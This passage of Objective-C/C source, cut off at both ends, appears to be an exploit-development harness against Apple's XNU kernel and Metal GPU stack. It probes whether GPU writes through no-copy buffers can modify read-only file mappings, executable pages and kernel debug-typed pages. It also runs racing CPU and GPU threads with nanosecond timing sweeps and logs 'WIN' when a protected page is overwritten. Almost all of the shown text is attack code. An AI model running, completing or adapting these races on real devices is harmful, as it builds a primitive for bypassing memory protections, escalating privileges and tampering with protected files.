    const char *safePath = atomic_load_explicit(&gFL_SafeExecValid,
                                                memory_order_acquire)
        ? gFL_SafeExecPath : NULL;
    if (!safePath) return;
    const size_t pg = gPageSize;
    int fd = open(safePath, O_RDONLY);
    if (fd < 0) {
        fl_log("gpu-write-rw: open failed errno=%d", errno);
        return;
    }
    uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_PRIVATE, fd, 0);
    if (rw == MAP_FAILED) {
        fl_log("gpu-write-rw: mmap failed errno=%d", errno);
        close(fd);
        return;
    }
    volatile uint8_t t0 = rw[0]; (void)t0;
    uint8_t saved[256];
    memcpy(saved, rw, sizeof(saved));
    uint32_t origWord = 0;
    memcpy(&origWord, saved, sizeof(origWord));
    uint32_t fileBefore = 0;
    if (pread(fd, &fileBefore, sizeof(fileBefore), 0) != (ssize_t)sizeof(fileBefore))
        fileBefore = 0;
    fl_log("gpu-write-rw: mapped origWord=0x%08x file_before=0x%08x",
           origWord, fileBefore);
    id<MTLBuffer> b =
        [gMTLDevice newBufferWithBytesNoCopy:rw
                                      length:pg
                                     options:MTLResourceStorageModeShared
                                 deallocator:^(void *p, NSUInteger l) {
        (void)p; (void)l;
    }];
    fl_log("gpu-write-rw: no-copy buffer=%s", b ? "ok" : "nil");
    if (b) {
        NSError *err = nil;
        BOOL primeOk = [gFLGMMU legacyCopyFrom:b words:pg / 4 error:&err];
        uint32_t primeWord = 0;
        if (primeOk && gFLGMMU.scratch)
            memcpy(&primeWord, gFLGMMU.scratch.contents, sizeof(primeWord));
        uint32_t marker[64];
        for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
        NSError *werr = nil;
        BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                           fromBytes:marker
                                           wordCount:64
                                               error:&werr];
        NSError *verr = nil;
        BOOL vok = [gFLGMMU legacyCopyFrom:b words:64 error:&verr];
        uint32_t afterWord = 0;
        if (vok && gFLGMMU.scratch)
            memcpy(&afterWord, gFLGMMU.scratch.contents, sizeof(afterWord));
        uint32_t fileAfter = 0;
        (void)pread(fd, &fileAfter, sizeof(fileAfter), 0);
        fl_log("gpu-write-rw: prime ok=%d prime_word=0x%08x write ok=%d "
               "after_gpu=0x%08x changed=%d file_after=0x%08x "
               "pagecache_changed=%d werr=%s verr=%s",
               primeOk ? 1 : 0, primeWord, wok ? 1 : 0, afterWord,
               afterWord == 0x57524954u ? 1 : 0, fileAfter,
               fileAfter == 0x57524954u ? 1 : 0,
               werr ? werr.localizedDescription.UTF8String : "?",
               verr ? verr.localizedDescription.UTF8String : "?");
        NSError *rerr = nil;
        BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                           fromBytes:saved
                                           wordCount:64
                                               error:&rerr];
        NSError *v2err = nil;
        BOOL v2ok = [gFLGMMU legacyCopyFrom:b words:64 error:&v2err];
        uint32_t restoredWord = 0;
        if (v2ok && gFLGMMU.scratch)
            memcpy(&restoredWord, gFLGMMU.scratch.contents, sizeof(restoredWord));
        uint32_t fileRestored = 0;
        (void)pread(fd, &fileRestored, sizeof(fileRestored), 0);
        fl_log("gpu-write-rw: restore ok=%d restored_gpu=0x%08x match_orig=%d "
               "file_restored=0x%08x rerr=%s v2err=%s",
               rok ? 1 : 0, restoredWord, restoredWord == origWord ? 1 : 0,
               fileRestored,
               rerr ? rerr.localizedDescription.UTF8String : "?",
               v2err ? v2err.localizedDescription.UTF8String : "?");
        b = nil;
    }
    munmap(rw, pg);
    close(fd);
}

static void fl_gpu_nocopy_probe_page(const char *tag, uint8_t *page,
                                     size_t pg, const uint8_t *saved,
                                     uint32_t origWord)
{
    if (!gMTLDevice || !gFLGMMU || !page) return;
    id<MTLBuffer> b =
        [gMTLDevice newBufferWithBytesNoCopy:page
                                      length:pg
                                     options:MTLResourceStorageModeShared
                                 deallocator:^(void *q, NSUInteger l) {
        (void)q; (void)l;
    }];
    fl_log("%s: no-copy buffer=%s", tag, b ? "ok" : "nil");
    if (!b) return;
    NSError *err = nil;
    BOOL primeOk = [gFLGMMU legacyCopyFrom:b words:pg / 4 error:&err];
    uint32_t primeWord = 0;
    if (primeOk && gFLGMMU.scratch)
        memcpy(&primeWord, gFLGMMU.scratch.contents, sizeof(primeWord));
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    NSError *werr = nil;
    BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                       fromBytes:marker
                                       wordCount:64
                                           error:&werr];
    NSError *verr = nil;
    BOOL vok = [gFLGMMU legacyCopyFrom:b words:64 error:&verr];
    uint32_t after = 0;
    if (vok && gFLGMMU.scratch)
        memcpy(&after, gFLGMMU.scratch.contents, sizeof(after));
    fl_log("%s: prime=%d prime_word=0x%08x write=%d after=0x%08x changed=%d "
           "werr=%s verr=%s",
           tag, primeOk ? 1 : 0, primeWord, wok ? 1 : 0, after,
           after == 0x57524954u ? 1 : 0,
           werr ? werr.localizedDescription.UTF8String : "?",
           verr ? verr.localizedDescription.UTF8String : "?");
    if (saved) {
        NSError *rerr = nil;
        BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                           fromBytes:saved
                                           wordCount:64
                                               error:&rerr];
        NSError *v2err = nil;
        BOOL v2ok = [gFLGMMU legacyCopyFrom:b words:64 error:&v2err];
        uint32_t restored = 0;
        if (v2ok && gFLGMMU.scratch)
            memcpy(&restored, gFLGMMU.scratch.contents, sizeof(restored));
        fl_log("%s: restore=%d restored=0x%08x match_orig=%d rerr=%s v2err=%s",
               tag, rok ? 1 : 0, restored, restored == origWord ? 1 : 0,
               rerr ? rerr.localizedDescription.UTF8String : "?",
               v2err ? v2err.localizedDescription.UTF8String : "?");
    }
    b = nil;
}

static void fl_gpu_anon_rx_write_test(void)
{
    if (!gMTLDevice || !gFLGMMU || !gPageSize) return;
    const size_t pg = gPageSize;
    uint8_t *anon = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANON, -1, 0);
    if (anon == MAP_FAILED) {
        fl_log("gpu-write-anon-rx: mmap failed errno=%d", errno);
        return;
    }
    uint32_t *ap = (uint32_t *)anon;
    for (int i = 0; i < 64; i++) ap[i] = 0x11223344u;
    if (mprotect(anon, pg, PROT_READ | PROT_EXEC) != 0) {
        fl_log("gpu-write-anon-rx: mprotect RX failed errno=%d", errno);
        munmap(anon, pg);
        return;
    }
    volatile uint8_t t = anon[0]; (void)t;
    uint8_t saved[256];
    memcpy(saved, anon, sizeof(saved));
    uint32_t origWord = 0;
    memcpy(&origWord, saved, sizeof(origWord));
    fl_gpu_nocopy_probe_page("gpu-write-anon-rx", anon, pg, saved, origWord);
    munmap(anon, pg);
}

static void fl_gpu_debug_write_tests(void)
{
    if (!gMTLDevice || !gFLGMMU || !gPageSize || !gFL_DebugReady ||
        !gFL_DebugMap || !gFL_DebugBuf || gFL_DebugSize < 3u * gPageSize) {
        fl_log("gpu-write-debug: skipped (debugReady=%d map=%d rwmap=%d)",
               gFL_DebugReady ? 1 : 0, gFL_DebugMap ? 1 : 0,
               gFL_DebugRWMap ? 1 : 0);
        return;
    }
    const size_t pg = gPageSize;

    // 1) Debug RX mapping page (vme_xnu_user_debug + RX PTE): should fault as
    // XNU_USER_DEBUG.  GPU write tells us whether XNU_USER_DEBUG frames are
    // writable through a read-only-but-wireable mapping.
    {
        size_t off = pg; // page 1
        uint8_t *p = gFL_DebugMap + off;
        uint8_t saved[256];
        memcpy(saved, gFL_DebugBuf + off, sizeof(saved));
        uint32_t origWord = 0;
        memcpy(&origWord, saved, sizeof(origWord));
        uint8_t dummy = 0;
        bool faulted = fl_safe_probe_byte(p, &dummy);
        fl_log("gpu-write-debug-rx: fault=%d first=0x%02x origWord=0x%08x",
               faulted ? 1 : 0, dummy, origWord);
        if (faulted)
            fl_gpu_nocopy_probe_page("gpu-write-debug-rx", p, pg, saved, origWord);
    }

    // 2) Debug RW mapping page (vme_xnu_user_debug + RW PTE): should fault as
    // XNU_USER_DEBUG *and* give Metal a writable memory entry.
    if (gFL_DebugRWMap) {
        size_t off = 2u * pg; // page 2
        uint8_t *p = gFL_DebugRWMap + off;
        uint8_t saved[256];
        memcpy(saved, gFL_DebugBuf + off, sizeof(saved));
        uint32_t origWord = 0;
        memcpy(&origWord, saved, sizeof(origWord));
        uint8_t dummy = 0;
        bool faulted = fl_safe_probe_byte(p, &dummy);
        fl_log("gpu-write-debug-rw: fault=%d first=0x%02x origWord=0x%08x",
               faulted ? 1 : 0, dummy, origWord);
        if (faulted)
            fl_gpu_nocopy_probe_page("gpu-write-debug-rw", p, pg, saved, origWord);
    } else {
        fl_log("gpu-write-debug-rw: skipped (no debug RW map)");
    }
}

static void fl_busy_wait_ns(long long ns)
{
    if (ns <= 0) return;
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    do {
        clock_gettime(CLOCK_MONOTONIC, &t1);
    } while (((long long)(t1.tv_sec - t0.tv_sec) * 1000000000LL +
              (long long)(t1.tv_nsec - t0.tv_nsec)) < ns);
}

static void fl_busy_wait_us(int us)
{
    fl_busy_wait_ns((long long)us * 1000LL);
}

static void fl_dbg_refault_static_probe(void)
{
    if (!gFL_DebugReady || !gFL_DebugRWMap || !gFL_DebugFd ||
        !gFL_DebugBuf || !gPageSize) {
        fl_log("dbg-refault-probe: skipped");
        return;
    }
    const size_t pg = gPageSize;
    (void)pwrite(gFL_DebugFd, gFL_DebugBuf, pg, 0);
    (void)fsync(gFL_DebugFd);
    sigjmp_buf jb;
    if (sigsetjmp(jb, 1) == 0) {
        fl_set_debug_jmp(&jb);
        __asm__ volatile("" ::: "memory");
        volatile uint8_t v = gFL_DebugRWMap[0];
        (void)v;
        fl_set_debug_jmp(NULL);
        fl_log("dbg-refault-probe: pwrite+fsync then RW-debug fault=ok");
    } else {
        fl_log("dbg-refault-probe: pwrite+fsync then RW-debug fault=SIGBUS "
               "code=%d addr=0x%llx map=%p",
               atomic_load(&gFL_LastSigcode),
               (unsigned long long)atomic_load(&gFL_LastSigaddr),
               gFL_DebugRWMap);
    }
}

static void *dbg_page_retype_worker(void *arg)
{
    (void)arg;
    if (!gFL_DebugReady || !gFL_DebugRWMap || !gFL_DebugFd || !gFL_DebugBuf ||
        !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long attempts = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        while (atomic_load_explicit(&gFL_DbgGpuBusy, memory_order_acquire) &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

        attempts++;
        int pgidx = (int)((attempts - 1u) % npages);
        size_t off = (size_t)pgidx * pg;
        // Phase 1: pwrite + fsync only this page -> clean, frame DEFAULT.
        (void)pwrite(gFL_DebugFd, gFL_DebugBuf + off, pg, (off_t)off);
        (void)fsync(gFL_DebugFd);
        atomic_fetch_add_explicit(&gFL_DbgPwriteOk, 1, memory_order_relaxed);

        // 100ns-granularity sweep: -50us .. +249.9us.
        long long d_ns = (long long)(((attempts - 1u) % 3000u) * 100u) -
                         50000LL;
        atomic_store_explicit(&gFL_DbgPageIdx, pgidx, memory_order_release);
        atomic_store_explicit(&gFL_DbgDelayNs, d_ns, memory_order_release);
        atomic_store_explicit(&gFL_DbgCurAttempt, attempts,
                              memory_order_release);
        atomic_store_explicit(&gFL_DbgGpuStart, (int)attempts,
                              memory_order_release);
        unsigned long spins = 0;
        while (atomic_load_explicit(&gFL_DbgGpuReady, memory_order_acquire) <
                   (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
            if ((++spins & 0xFFFFu) == 0) usleep(50);
        }
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

        atomic_store_explicit(&gFL_DbgGo, (int)attempts, memory_order_release);

        if (d_ns > 0) fl_busy_wait_ns(d_ns);

        bool busyBefore = atomic_load_explicit(&gFL_DbgGpuBusy,
                                               memory_order_acquire) != 0;
        sigjmp_buf jb;
        bool refaulted = false;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            volatile uint8_t v = gFL_DebugRWMap[off];
            (void)v;
            fl_set_debug_jmp(NULL);
            refaulted = true;
            atomic_fetch_add_explicit(&gFL_DbgRefaultOk, 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_DbgRefaultedId, attempts,
                                  memory_order_release);
        } else {
            atomic_fetch_add_explicit(&gFL_DbgSigbus, 1,
                                      memory_order_relaxed);
            if (atomic_exchange_explicit(&gFL_DbgSigbusLogged, 1,
                                         memory_order_relaxed) == 0) {
                fl_log("v1.11 refault signal=%d code=%d addr=0x%llx map=%p "
                       "attempt=%lu delay_ns=%lld pg=%d",
                       atomic_load(&gFL_LastSignum),
                       atomic_load(&gFL_LastSigcode),
                       (unsigned long long)atomic_load(&gFL_LastSigaddr),
                       gFL_DebugRWMap, attempts, d_ns, pgidx);
            }
        }
        bool busyAfter = atomic_load_explicit(&gFL_DbgGpuBusy,
                                              memory_order_acquire) != 0;
        if (refaulted && (busyBefore || busyAfter)) {
            atomic_fetch_add_explicit(&gFL_DbgRefaultDuringGpu, 1,
                                      memory_order_relaxed);
        }
        atomic_store_explicit(&gFL_DbgRefaultPhase, attempts,
                              memory_order_release);

        spins = 0;
        while (atomic_load_explicit(&gFL_DbgGpuBusy, memory_order_acquire) &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
            if ((++spins & 0xFFFFu) == 0) usleep(50);
        }
        // Rotation across 8 pages gives each page ~8 attempts of unpin
        // cooldown without a serial sleep.
        atomic_fetch_add_explicit(&gFL_DbgRetypeIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *dbg_page_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugRWMap || !gFL_DebugPlainMap ||
        !gFL_DebugBuf || !gPageSize || !gFL_DebugSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    int seen = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        int start = atomic_load_explicit(&gFL_DbgGpuStart,
                                         memory_order_acquire);
        if (start == seen) {
            fl_cpu_relax();
            continue;
        }
        seen = start;
        unsigned long attemptId = atomic_load_explicit(&gFL_DbgCurAttempt,
                                                       memory_order_acquire);
        long long d_ns = atomic_load_explicit(&gFL_DbgDelayNs,
                                              memory_order_acquire);
        int pgidx = atomic_load_explicit(&gFL_DbgPageIdx,
                                         memory_order_acquire);
        if (pgidx < 0 || (size_t)pgidx >= npages) pgidx = 0;
        size_t off = (size_t)pgidx * pg;
        atomic_store_explicit(&gFL_DbgGpuReady, start, memory_order_release);
        while (atomic_load_explicit(&gFL_DbgGo, memory_order_acquire) <
                   start &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        if (d_ns < 0) fl_busy_wait_ns(-d_ns);
        atomic_store_explicit(&gFL_DbgGpuBusy, 1, memory_order_release);
        atomic_store_explicit(&gFL_DbgGpuAck, start, memory_order_release);
        @autoreleasepool {
            uint8_t *p = gFL_DebugPlainMap + off;
            uint8_t saved[256];
            memcpy(saved, gFL_DebugBuf + off, sizeof(saved));
            uint32_t origWord = 0;
            memcpy(&origWord, saved, sizeof(origWord));
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            if (b) {
                NSError *err = nil;
                BOOL primeOk = [gFLGMMU legacyCopyFrom:b
                                                  words:pg / 4
                                                  error:&err];
                if (!primeOk) {
                    atomic_fetch_add_explicit(&gFL_DbgPrimeFail, 1,
                                              memory_order_relaxed);
                } else {
                    atomic_fetch_add_explicit(&gFL_DbgPrimeOk, 1,
                                              memory_order_relaxed);
                }
                while (atomic_load_explicit(&gFL_DbgRefaultPhase,
                                            memory_order_acquire) <
                           attemptId &&
                       !atomic_load_explicit(&gFL_Stop,
                                             memory_order_relaxed)) {
                    fl_cpu_relax();
                }
                if (primeOk) {
                    NSError *werr = nil;
                    BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                       fromBytes:marker
                                                       wordCount:64
                                                           error:&werr];
                    NSError *verr = nil;
                    BOOL vok = [gFLGMMU legacyCopyFrom:b
                                                  words:64
                                                  error:&verr];
                    uint32_t after = 0;
                    if (vok && gFLGMMU.scratch)
                        memcpy(&after, gFLGMMU.scratch.contents,
                               sizeof(after));
                    if (wok)
                        atomic_fetch_add_explicit(&gFL_DbgGpuWritesOk, 1,
                                                  memory_order_relaxed);
                    if (after == 0x57524954u) {
                        unsigned long n = atomic_fetch_add_explicit(
                            &gFL_DbgGpuChanged, 1,
                            memory_order_relaxed) + 1;
                        bool raced = atomic_load_explicit(
                            &gFL_DbgRefaultedId,
                            memory_order_acquire) == attemptId;
                        if (raced) {
                            unsigned long w = atomic_fetch_add_explicit(
                                &gFL_DbgWinChanged, 1,
                                memory_order_relaxed) + 1;
                            fl_log("v1.11 dbg-gpu: WIN n=%lu attempt=%lu "
                                   "after=0x%08x orig=0x%08x prime=%d write=%d "
                                   "delay_ns=%lld pg=%d",
                                   w, attemptId, after, origWord,
                                   primeOk ? 1 : 0, wok ? 1 : 0,
                                   d_ns, pgidx);
                        } else if (atomic_exchange_explicit(
                                       &gFL_DbgGpuChangedLogged, 1,
                                       memory_order_relaxed) == 0) {
                            fl_log("v1.11 dbg-gpu: CHANGED n=%lu attempt=%lu "
                                   "after=0x%08x orig=0x%08x "
                                   "(no refault overlap) delay_ns=%lld pg=%d",
                                   n, attemptId, after, origWord, d_ns, pgidx);
                        }
                    }
                    NSError *rerr = nil;
                    BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                       fromBytes:saved
                                                       wordCount:64
                                                           error:&rerr];
                    NSError *v2err = nil;
                    BOOL v2ok = [gFLGMMU legacyCopyFrom:b
                                                  words:64
                                                  error:&v2err];
                    uint32_t restored = 0;
                    if (v2ok && gFLGMMU.scratch)
                        memcpy(&restored, gFLGMMU.scratch.contents,
                               sizeof(restored));
                    if (rok && restored == origWord)
                        atomic_fetch_add_explicit(&gFL_DbgGpuRestored, 1,
                                                  memory_order_relaxed);
                }
                b = nil;
            }
            atomic_fetch_add_explicit(&gFL_DbgGpuIters, 1,
                                      memory_order_relaxed);
        }
        atomic_store_explicit(&gFL_DbgGpuBusy, 0, memory_order_release);
    }
    return NULL;
}

static int gFL_DmapTraceFd = -1;
static void fl_dmap_trace_init(void)
{
    if (gFL_DmapTraceFd >= 0) return;
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!docs.length) return;
    NSString *path = [docs stringByAppendingPathComponent:@"dmap-trace.txt"];
    gFL_DmapTraceFd = open(path.fileSystemRepresentation,
                           O_WRONLY | O_CREAT | O_TRUNC, 0600);
}

static void fl_dmap_trace_write(unsigned long attempt, long long d_ns,
                                unsigned long faultOk, unsigned long pwriteOk,
                                unsigned long primeOk, unsigned long primeFail,
                                unsigned long stale)
{
    if (gFL_DmapTraceFd < 0) fl_dmap_trace_init();
    if (gFL_DmapTraceFd < 0) return;
    char b[256];
    int n = snprintf(b, sizeof(b),
                     "attempt=%lu delay_ns=%lld fault=%lu pwrite_ok=%lu "
                     "prime_ok=%lu prime_fail=%lu stale=%lu\n",
                     attempt, d_ns, faultOk, pwriteOk, primeOk, primeFail,
                     stale);
    if (n > 0) {
        (void)pwrite(gFL_DmapTraceFd, b, (size_t)n, 0);
        (void)ftruncate(gFL_DmapTraceFd, n);
        (void)fsync(gFL_DmapTraceFd);
        (void)fcntl(gFL_DmapTraceFd, F_FULLFSYNC, 0);
    }
}

static void fl_stage_trace_write(const char *line)
{
    if (gFL_DmapTraceFd < 0) fl_dmap_trace_init();
    if (gFL_DmapTraceFd < 0) return;
    char b[512];
    int n = snprintf(b, sizeof(b), "%s\n", line ? line : "");
    if (n > 0) {
        (void)pwrite(gFL_DmapTraceFd, b, (size_t)n, 0);
        (void)ftruncate(gFL_DmapTraceFd, n);
        (void)fsync(gFL_DmapTraceFd);
        (void)fcntl(gFL_DmapTraceFd, F_FULLFSYNC, 0);
    }
}

static void fl_fs_note_ok_delay(long long d)
{
    long long cur = atomic_load_explicit(&gFL_FsPrimeOkMaxNs,
                                         memory_order_relaxed);
    while (d > cur &&
           !atomic_compare_exchange_weak_explicit(
               &gFL_FsPrimeOkMaxNs, &cur, d, memory_order_relaxed,
               memory_order_relaxed)) {}
}

static void fl_fs_note_fail_delay(long long d)
{
    long long cur = atomic_load_explicit(&gFL_FsPrimeFailMinNs,
                                         memory_order_relaxed);
    while (d < cur &&
           !atomic_compare_exchange_weak_explicit(
               &gFL_FsPrimeFailMinNs, &cur, d, memory_order_relaxed,
               memory_order_relaxed)) {}
}

static void fl_fs_note_ok_delta(long long d)
{
    long long cur = atomic_load_explicit(&gFL_FsOkDeltaMax,
                                         memory_order_relaxed);
    while (d > cur &&
           !atomic_compare_exchange_weak_explicit(
               &gFL_FsOkDeltaMax, &cur, d, memory_order_relaxed,
               memory_order_relaxed)) {}
}

static void fl_fs_note_fail_delta(long long d)
{
    long long cur = atomic_load_explicit(&gFL_FsFailDeltaMin,
                                         memory_order_relaxed);
    while (d < cur &&
           !atomic_compare_exchange_weak_explicit(
               &gFL_FsFailDeltaMin, &cur, d, memory_order_relaxed,
               memory_order_relaxed)) {}
}

static void *dbg_fs_cpu_worker(void *arg)
{
    (void)arg;
    if (!gFL_DebugReady || !gFL_DebugRWMap || !gFL_DebugFd ||
        !gFL_DebugBuf || !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long completed = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        unsigned long attempts = completed + 1;
        int pgidx = (int)((attempts - 1u) % npages);
        size_t off = (size_t)pgidx * pg;
        /* Ensure the page is USER_DEBUG before the race. */
        sigjmp_buf jb;
        bool faulted = false;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            volatile uint8_t v = gFL_DebugRWMap[off];
            (void)v;
            fl_set_debug_jmp(NULL);
            faulted = true;
            atomic_fetch_add_explicit(&gFL_FsFaultOk, 1,
                                      memory_order_relaxed);
        } else {
            unsigned long sb = atomic_fetch_add_explicit(
                &gFL_FsFaultSigbus, 1, memory_order_relaxed) + 1;
            if (sb == 1)
                fl_log("v1.11 fsweep: reset fault SIGBUS code=%d",
                       atomic_load(&gFL_LastSigcode));
        }
        if (!faulted) { usleep(100); continue; }
        long long d_ns = (long long)((attempts - 1u) % 2001u) * 5LL;
        atomic_store_explicit(&gFL_FsPage, pgidx, memory_order_release);
        atomic_store_explicit(&gFL_FsDelayNs, d_ns, memory_order_release);
        atomic_store_explicit(&gFL_FsPageReady, (int)attempts,
                              memory_order_release);
        while (atomic_load_explicit(&gFL_FsGpuWait,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        fl_dmap_trace_write(attempts, d_ns,
                            atomic_load(&gFL_FsFaultOk),
                            atomic_load(&gFL_FsPwriteOk),
                            atomic_load(&gFL_FsPrimeOk),
                            atomic_load(&gFL_FsPrimeFail),
                            atomic_load(&gFL_FsStaleCand));
        atomic_store_explicit(&gFL_FsGo, (int)attempts, memory_order_release);
        if (d_ns > 0) fl_busy_wait_ns(d_ns);
        ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf + off, pg, (off_t)off);
        if (wr == (ssize_t)pg) {
            atomic_fetch_add_explicit(&gFL_FsPwriteOk, 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_FsPwriteDoneNs, fl_now_ns(),
                                  memory_order_relaxed);
            atomic_store_explicit(&gFL_FsPwriteOkId, (int)attempts,
                                  memory_order_release);
        } else {
            atomic_store_explicit(&gFL_FsPwriteDoneNs, fl_now_ns(),
                                  memory_order_relaxed);
            atomic_store_explicit(&gFL_FsPwriteOkId, -(int)attempts,
                                  memory_order_release);
        }
        atomic_store_explicit(&gFL_FsPwriteDone, (int)attempts,
                              memory_order_release);
        while (atomic_load_explicit(&gFL_FsGpuDone,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        atomic_fetch_add_explicit(&gFL_FsIters, 1, memory_order_relaxed);
        completed = attempts;
    }
    return NULL;
}

static void *dbg_fs_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugPlainMap || !gFL_DebugSize ||
        !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t words = pg / sizeof(uint32_t);
    const size_t npages = gFL_DebugSize / pg;
    NSUInteger tg = 64;
    NSUInteger groups = (words + tg - 1) / tg;
    int next = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        next++;
        while (atomic_load_explicit(&gFL_FsPageReady,
                                    memory_order_acquire) < next &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        int pgidx = atomic_load_explicit(&gFL_FsPage, memory_order_acquire);
        long long d_ns = atomic_load_explicit(&gFL_FsDelayNs,
                                              memory_order_acquire);
        if (pgidx < 0 || (size_t)pgidx >= npages) pgidx = 0;
        size_t off = (size_t)pgidx * pg;
        @autoreleasepool {
            uint8_t *p = gFL_DebugPlainMap + off;
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            id<MTLCommandBuffer> cb = nil;
            bool encOk = false;
            if (b) {
                cb = [gFLGMMU.legacyQueue commandBuffer];
                id<MTLComputeCommandEncoder> enc =
                    cb ? [cb computeCommandEncoder] : nil;
                if (enc) {
                    [enc setComputePipelineState:gFLGMMU.legacyPipeline];
                    [enc setBuffer:b offset:0 atIndex:0];
                    [enc setBuffer:gFLGMMU.scratch offset:0 atIndex:1];
                    [enc dispatchThreadgroups:MTLSizeMake(groups, 1, 1)
                        threadsPerThreadgroup:MTLSizeMake(tg, 1, 1)];
                    [enc endEncoding];
                    encOk = true;
                }
            }
            atomic_store_explicit(&gFL_FsGpuWait, next, memory_order_release);
            while (atomic_load_explicit(&gFL_FsGo, memory_order_acquire) < next &&
                   !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
                fl_cpu_relax();
            }
            (void)d_ns;
            if (!b || !cb || !encOk) {
                atomic_fetch_add_explicit(&gFL_FsPrimeFail, 1,
                                          memory_order_relaxed);
            } else {
                bool pwriteBefore = atomic_load_explicit(
                    &gFL_FsPwriteOkId, memory_order_acquire) == next;
                unsigned long long commitStartNs = fl_now_ns();
                [cb commit];
                [cb waitUntilCompleted];
                unsigned long long commitDoneNs = fl_now_ns();
                bool pwriteAfterId = atomic_load_explicit(
                    &gFL_FsPwriteOkId, memory_order_acquire) == next;
                unsigned long long pwriteDoneNs = atomic_load_explicit(
                    &gFL_FsPwriteDoneNs, memory_order_relaxed);
                BOOL primeOk = (cb.status == MTLCommandBufferStatusCompleted);
                int bi = (int)(d_ns / 1000LL);
                if (bi < 0) bi = 0;
                if (bi >= FL_FS_BUCKETS) bi = FL_FS_BUCKETS - 1;
                long long dstart = pwriteAfterId
                    ? (long long)(pwriteDoneNs - commitStartNs)
                    : 0;
                if (primeOk) {
                    atomic_fetch_add_explicit(&gFL_FsPrimeOk, 1,
                                              memory_order_relaxed);
                    atomic_fetch_add_explicit(&gFL_FsBOk[bi], 1,
                                              memory_order_relaxed);
                    fl_fs_note_ok_delay(d_ns);
                    if (pwriteAfterId)
                        fl_fs_note_ok_delta(dstart);
                    else
                        atomic_fetch_add_explicit(&gFL_FsOkLate, 1,
                                                  memory_order_relaxed);
                } else {
                    atomic_fetch_add_explicit(&gFL_FsPrimeFail, 1,
                                              memory_order_relaxed);
                    atomic_fetch_add_explicit(&gFL_FsBFail[bi], 1,
                                              memory_order_relaxed);
                    fl_fs_note_fail_delay(d_ns);
                    if (pwriteAfterId && pwriteDoneNs &&
                        pwriteDoneNs < commitStartNs) {
                        unsigned long n = atomic_fetch_add_explicit(
                            &gFL_FsStaleCand, 1, memory_order_relaxed) + 1;
                        atomic_fetch_add_explicit(&gFL_FsStalePre, 1,
                                                  memory_order_relaxed);
                        atomic_fetch_add_explicit(&gFL_FsBStale[bi], 1,
                                                  memory_order_relaxed);
                        if (n <= 16)
                            fl_log("v1.11 fsweep STALE-CANDIDATE n=%lu attempt=%d "
                                   "delay_ns=%lld pwrite_before=1", n, next,
                                   d_ns);
                    } else if (pwriteAfterId && pwriteDoneNs &&
